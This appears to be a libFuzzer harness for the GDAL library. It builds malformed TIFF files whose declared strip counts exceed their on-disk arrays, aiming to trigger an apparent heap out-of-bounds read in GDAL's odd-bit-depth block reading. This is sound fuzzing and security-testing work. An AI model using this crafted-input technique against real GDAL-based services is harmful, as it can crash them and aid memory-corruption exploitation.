#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>

#include "gdal.h"
#include "cpl_conv.h"
#include "cpl_string.h"
#include "cpl_vsi.h"
#include "gdal_priv.h"
#include "gdal_utils.h"
#include "gdal_frmts.h"

static void EnsureInit()
{
    static bool bInit = false;
    if( !bInit )
    {
        CPLSetConfigOption("GDAL_DATA", "/tmp");
        CPLSetConfigOption("CPL_TMPDIR", "/tmp");
        GDALAllRegister();
        bInit = true;
    }
}

// Little-endian helpers for building a minimal classic TIFF.
static void put16(std::vector<uint8_t>& v, uint16_t x)
{
    v.push_back(static_cast<uint8_t>(x & 0xff));
    v.push_back(static_cast<uint8_t>((x >> 8) & 0xff));
}
static void put32(std::vector<uint8_t>& v, uint32_t x)
{
    v.push_back(static_cast<uint8_t>(x & 0xff));
    v.push_back(static_cast<uint8_t>((x >> 8) & 0xff));
    v.push_back(static_cast<uint8_t>((x >> 16) & 0xff));
    v.push_back(static_cast<uint8_t>((x >> 24) & 0xff));
}

#include <vector>

// TIFF tag type constants
#define T_SHORT 3
#define T_LONG  4

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{
    EnsureInit();

    if( size < 16 )
        return 0;

    // Carve the fields that control the root-cause condition:
    //   bits per sample (odd -> GTiffOddBitsBand), image geometry,
    //   rows-per-strip (affects td_nstrips), and the DECLARED strip-count
    //   tag count (tdir_count) which we deliberately inflate past the
    //   actually-allocated on-disk strip arrays. libTIFF allocates based on
    //   the declared count but the data region is short, so IsBlockAvailable
    //   can index past the heap allocation.
    uint16_t nBitsPerSample = static_cast<uint16_t>(1 + (data[0] % 32)); // 1..32, odd values -> GTiffOddBitsBand
    if( nBitsPerSample == 0 ) nBitsPerSample = 1;

    uint16_t nWidth  = static_cast<uint16_t>(1 + ((data[1] | (data[2] << 8)) % 2048));
    uint16_t nHeight = static_cast<uint16_t>(1 + ((data[3] | (data[4] << 8)) % 2048));
    uint16_t nRowsPerStrip = static_cast<uint16_t>(1 + (data[5] % 64));

    // The declared strip-count tag count (tdir_count). Give the fuzzer the
    // full 16-bit range: it can be far larger than the real number of strips
    // on disk, which is exactly the assumption IsBlockAvailable violates.
    uint16_t nDeclaredStripCount =
        static_cast<uint16_t>(1 + ((data[6] | (data[7] << 8)) % 4096));

    // Actual on-disk strip array length — intentionally tiny / independent of
    // the declared count. Keep small so the arrays libtiff fetches are short.
    uint16_t nOnDiskStripCount = static_cast<uint16_t>(1 + (data[8] % 4));

    // Build a minimal, uncompressed, single-sample strip-based TIFF.
    std::vector<uint8_t> tif;

    // Header: little-endian classic TIFF.
    tif.push_back('I'); tif.push_back('I');
    put16(tif, 42);
    put32(tif, 8); // offset to first IFD

    // We'll build the IFD with these tags:
    //  ImageWidth(256), ImageLength(257), BitsPerSample(258),
    //  Compression(259)=1, Photometric(262)=1, StripOffsets(273),
    //  RowsPerStrip(278), StripByteCounts(279), SamplesPerPixel(277)=1,
    //  PlanarConfig(284)=1, SampleFormat(339)=1
    // StripOffsets / StripByteCounts use declared count but short on-disk data.

    const uint16_t nTags = 11;

    // Layout: header(8) + IFD. IFD = 2 + 12*nTags + 4(next IFD ptr).
    const uint32_t ifdStart = 8;
    const uint32_t ifdSize  = 2 + 12u * nTags + 4u;
    uint32_t extra = ifdStart + ifdSize;

    // Out-of-line arrays for StripOffsets and StripByteCounts.
    // These are sized by nOnDiskStripCount (short), but the tag count field
    // will declare nDeclaredStripCount (potentially much larger).
    // Each entry is a LONG (4 bytes) when count > 1.
    uint32_t stripOffArrayPos = extra;
    std::vector<uint32_t> stripOffs(nOnDiskStripCount);
    std::vector<uint32_t> stripBC(nOnDiskStripCount);

    // Reserve space in file for the actual arrays (on-disk short count).
    uint32_t stripOffArrayBytes = 4u * nOnDiskStripCount;
    uint32_t stripBCArrayPos = stripOffArrayPos + stripOffArrayBytes;
    uint32_t stripBCArrayBytes = 4u * nOnDiskStripCount;
    uint32_t pixelDataPos = stripBCArrayPos + stripBCArrayBytes;

    // A small pixel data region (not enough for all declared strips).
    uint32_t pixelDataBytes = 256;
    for( uint16_t i = 0; i < nOnDiskStripCount; ++i )
    {
        stripOffs[i] = pixelDataPos; // all point into the small region
        stripBC[i] = 16;
    }

    // Helper to emit a tag entry: tag, type, count, value/offset.
    auto putTag = [&](uint16_t tag, uint16_t type, uint32_t count, uint32_t value)
    {
        put16(tif, tag);
        put16(tif, type);
        put32(tif, count);
        put32(tif, value);
    };

    // Build IFD.
    put16(tif, nTags);

    putTag(256, T_SHORT, 1, nWidth);          // ImageWidth
    putTag(257, T_SHORT, 1, nHeight);         // ImageLength
    putTag(258, T_SHORT, 1, nBitsPerSample);  // BitsPerSample (odd -> OddBitsBand)
    putTag(259, T_SHORT, 1, 1);               // Compression = none
    putTag(262, T_SHORT, 1, 1);               // Photometric = BlackIsZero
    // StripOffsets: declared count is inflated; array only holds on-disk count.
    putTag(273, T_LONG, nDeclaredStripCount, stripOffArrayPos);
    putTag(277, T_SHORT, 1, 1);               // SamplesPerPixel
    putTag(278, T_SHORT, 1, nRowsPerStrip);   // RowsPerStrip
    // StripByteCounts: likewise inflated declared count.
    putTag(279, T_LONG, nDeclaredStripCount, stripBCArrayPos);
    putTag(284, T_SHORT, 1, 1);               // PlanarConfig = contig
    putTag(339, T_SHORT, 1, 1);               // SampleFormat = unsigned int

    put32(tif, 0); // next IFD offset = 0

    // Pad to extra start if needed (should already be aligned).
    while( tif.size() < stripOffArrayPos )
        tif.push_back(0);

    // Emit StripOffsets array (short, on-disk count).
    for( uint16_t i = 0; i < nOnDiskStripCount; ++i )
        put32(tif, stripOffs[i]);
    // Emit StripByteCounts array.
    for( uint16_t i = 0; i < nOnDiskStripCount; ++i )
        put32(tif, stripBC[i]);

    // Pixel data region (small, and we also splice in the raw fuzz tail so
    // mutations reach the decoder for odd-bits unpacking).
    size_t tail_off = 9;
    for( uint32_t i = 0; i < pixelDataBytes; ++i )
    {
        size_t src = tail_off + i;
        tif.push_back(src < size ? data[src] : 0);
    }

    CPLPushErrorHandler(CPLQuietErrorHandler);

    const char* pszMemFile = "/vsimem/h3_oddbits.tif";
    VSILFILE* fp = VSIFileFromMemBuffer(
        pszMemFile,
        reinterpret_cast<GByte*>(tif.data()),
        static_cast<vsi_l_offset>(tif.size()),
        FALSE );
    if( fp )
        VSIFCloseL(fp);

    // Open read-only so the DEFER_STRILE_LOAD optimized path in
    // IsBlockAvailable (eAccess == GA_ReadOnly) is exercised.
    GDALDatasetH hDS = GDALOpen(pszMemFile, GA_ReadOnly);
    if( hDS != nullptr )
    {
        GDALDataset* poDS = reinterpret_cast<GDALDataset*>(hDS);
        int nBands = poDS->GetRasterCount();
        for( int b = 1; b <= nBands && b <= 4; ++b )
        {
            GDALRasterBand* poBand = poDS->GetRasterBand(b);
            if( poBand == nullptr )
                continue;

            int nBXSize = 0, nBYSize = 0;
            poBand->GetBlockSize(&nBXSize, &nBYSize);
            if( nBXSize <= 0 || nBYSize <= 0 )
                continue;

            int nXBlocks = (poBand->GetXSize() + nBXSize - 1) / nBXSize;
            int nYBlocks = (poBand->GetYSize() + nBYSize - 1) / nBYSize;
            if( nXBlocks < 1 ) nXBlocks = 1;
            if( nYBlocks < 1 ) nYBlocks = 1;

            // Route H3: ReadBlock -> GTiffOddBitsBand::IReadBlock ->
            // IsBlockAvailable with an nBlockId derived from block geometry.
            // Drive every block so a declared-count-vs-array-size mismatch
            // surfaces at this read-path call site (distinct from the PoC's
            // CreateCopy coverage-query site).
            void* pBuf = CPLMalloc(static_cast<size_t>(nBXSize) * nBYSize * 8);
            if( pBuf )
            {
                for( int by = 0; by < nYBlocks && by < 64; ++by )
                {
                    for( int bx = 0; bx < nXBlocks && bx < 64; ++bx )
                    {
                        poBand->ReadBlock(bx, by, pBuf);
                    }
                }
                CPLFree(pBuf);
            }

            // Also exercise the coverage-status query on this band (a
            // different internal caller of IsBlockAvailable) over a window
            // that spans multiple blocks, so the same odd-bits dataset is
            // interrogated through a second entry point.
            double dfPct = 0.0;
            poBand->GetDataCoverageStatus(
                0, 0, poBand->GetXSize(), poBand->GetYSize(),
                0, &dfPct);
        }

        GDALClose(hDS);
    }

    CPLPopErrorHandler();
    VSIUnlink(pszMemFile);

    return 0;
}